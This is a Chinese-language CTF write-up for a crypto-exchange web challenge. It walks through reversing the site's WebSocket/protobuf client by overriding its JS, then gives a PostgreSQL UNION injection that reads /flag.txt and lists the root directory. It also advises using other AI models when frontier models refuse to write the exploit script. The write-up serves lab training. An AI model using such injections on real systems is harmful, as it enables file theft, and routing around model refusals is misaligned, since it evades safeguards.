# 预期解题思路

先进入界面看看功能，直接注册登录就行

![界面](images/1.png)

进入界面会发现一个很奇怪的事情，我们操作的时候居然没有抓到新的数据包，然后这个图标居然还能继续加载

仔细观察流量里面会发现其中藏了一个WebSocket连接

我们稍微看一下，整个站点只有注册，登录是RESTful请求稍微测试也没什么发现，准备测试WebSocket

![资源](images/2.png)

这里直接看一下资源，只有一个JS文件就好办了，直接逆这个JS文件里面怎么实现的就好了，其实这部分可以交给AI了，但是这里还是演示没AI的情况下是怎么逆的

首先把这个js下载下来，然后把他beautify一下，方便我们阅读

![WS](images/3.png)

先搜一下URL,直接定位到关键函数getWsUrl,然后搜索引用,找到openSocket,看函数名就知道是管理Socket连接的

```javascript
getWsUrl() {
    return `${window.location.protocol==="https:"?"wss:":"ws:"}//${window.location.host}/ws`
}
```

![getWsUrl_refrence](images/4.png)

这里我们先了解一下WebSocket怎么通信的，这个握手这些就不说了，可以在网上找到很详细的说明，WebSocket的特性就是支持双向通信，传统的HTTP只允许客户端向服务器发送请求的时候服务器才能返回数据，WebSocket在连接建立之后的任何时候都能收发信息，服务器也可以主动向客户端发送信息，所有有两个事件，一个是发送信息，一个是接收信息

![WebSocket](images/5.png)

这里后面的内容我就不截图了，直接放代码片段给你们


```javascript
openSocket() {
    if (!this.token || !this.signingKey || this.manuallyClosed) return;
    this.clearTimers(), this.setState("connecting");
    const t = new WebSocket(this.getWsUrl());
    t.binaryType = "arraybuffer", this.ws = t, t.onopen = () => {
        this.ws === t && (this.setState("authenticating"), this.sendRaw({
            requestId: `auth-${++this.reqCounter}`,
            auth: {
                accessToken: this.token ?? ""
            }
        }))
    }, t.onmessage = e => {
        if (this.ws !== t || !(e.data instanceof ArrayBuffer)) return;
        let r;
        try {
            r = w4(e.data)
        } catch {
            return
        }
        this.handleServerMessage(r)
    }, t.onerror = () => {}, t.onclose = () => {
        if (this.ws === t && (this.ws = null, this.clearTimers(), this.rejectAllPending(new Error("WebSocket connection closed")), this.setState("disconnected"), !this.manuallyClosed && this.token)) {
            const e = Math.min(8e3, 1e3 * Math.pow(1.6, this.reconnectAttempts));
            this.reconnectAttempts += 1, this.reconnectTimer = setTimeout(() => {
                this.openSocket()
            }, e)
        }
    }
}
```

这里注意这个`t.onmessage`这个，这个是接收服务器的信息的时候的处理函数，跟进去看关键片段是`w4(e.data)`,搜索w4这个函数

```javascript
function w4(n) {
    const t = n instanceof Uint8Array ? n : new Uint8Array(n);
    return b4.decode(t)
}
```

w4就是做了一个类型转换，转成了Uint8Array，然后传入b4.decode,我们继续跟进去，搜索`b4`

```javascript
const {
    ClientMessage: Pc,
    ServerMessage: b4,
    OrderSide: oi,
    OrderType: Qf,
    OrderStatus: nu
} = p4;
```

这个b4是p4.ServerMessage, 继续跟进去, 这个p4就很长了，其实这个就是我们的Protobuf生成的代码，后面如果再继续手动分析就不太友好了，我们改为动调

![](images/7.png)

这里我们直接右键这个js,选择override,然后选一个文件夹我们就可以开始进行修改了

![](images/8.png)

找到这个p4赋值的地方，直接在下面加一行这个，把模块里面的内容到处出来

```javascript
window.protobuf = mt.coinexchange;
```

然后我们还需要复用这个ws，同样的方法把ws导出出来,在opensocket里面赋值t.ws(当前模块的共享ws)的地方，把他也赋值给window.ws,window这个变量是全局的，我们一会在控制台也可以用

```javascript
window.ws = t;
```

刷新页面后直接在控制台输入`protobuf`和`ws`，看到已经成功输出内容了，这届导出成功了，接下来我们在控制台中就可以调试protobuf了，一般前端的JS调试大概就是这样，override然后插桩调试

![](images/12.png)

上面这个图就是导出的protobuf，实际上这里面还包含了签名算法

但是这里是做了签名，手动发包还是比较复杂，所以我们要做的是观察脚本原本是怎么发包的，我们复用他的方法，这样会省去很多时间，但是对个人的脚本分析能力有一点要求

我们直接使用瞪眼法发现这些方法都是包含在`class E4`里面，我们直接在他的构造方法里面插入一行代码，导出到window,这样我们在控制台就能调用了

```javascript
constructor(t) {
    Sn(this, "ws", null);
    Sn(this, "token", null);
    Sn(this, "signingKey", null);
    Sn(this, "handlers");
    Sn(this, "state", "disconnected");
    Sn(this, "manuallyClosed", !1);
    Sn(this, "reconnectTimer", null);
    Sn(this, "heartbeatTimer", null);
    Sn(this, "reconnectAttempts", 0);
    Sn(this, "reqCounter", 0);
    Sn(this, "pending", new Map);
    this.handlers = t;
    window.client = this; //这个是我们插入的导出代码，把整个class导出到window
}
```

这里插入了之后刷新一下,输入下面的代码就能尝试调用ws发包了

```javascript
await window.client.getKlines("BTC/USDT",1)
```

然后就这样注入就可以了

![](images/13.png)

我这里简单演示一下，实际上这题也提示了建议使用AI编写脚本，因为对js代码进行分析逆向动调属于高级操作了，对于选手来说压力比较大，我更推荐的方法是让AI写脚本来进行脚本发包，这也是为什么本次比赛允许选手使用AI

我这里把AI写的脚本也放到WP里面，这个是使用Gemini 4 Neon编写的，如果你的模型写不了可以试试Gemini

![](images/11.png)

这里简单演示一下最终的注入点，具体的Payload下面有，还是建议各位自己尝试一下，这个WebSocket这一步很难，但是注入的话可以自己按照教程一步一步试一试

逆向过程可以AI辅助提效，后面写脚本不太行，前沿AI模型都会拒绝，可以使用国产模型替代，我这里是让AI写一个debug脚本，然后自己一步步发包手工注，数据量不大手工够了

## EXP

这里只做最简单的演示

> Function: GetKlinesRequest.symbol


```sql
# 这里有两段子查询，第一段是读文件，第二段是列目录，可以稍微看一下，主要是读文件
' UNION SELECT (1),(2),(3),(4),
  (SELECT ascii(substr((select pg_read_file('/flag.txt')),4,1))),
  ((SELECT ascii(substr((SELECT STRING_AGG(f, ',') FROM pg_ls_dir('/') AS f),1,1))))--
```

![Terminal](./images/efca8c07-cc0a-4fa0-a1b9-8d38198d9592.png)

![Flag](./images/Snipaste_2026-12-03_02-19-13.png)

## 启动环境

在CoinExchange/source目录下构建容器

```bash
docker build -t coin-exchange:latest .
```

启动容器

```
docker run -p 3000:3000 --name coin-exchange -d coin-exchange:latest
```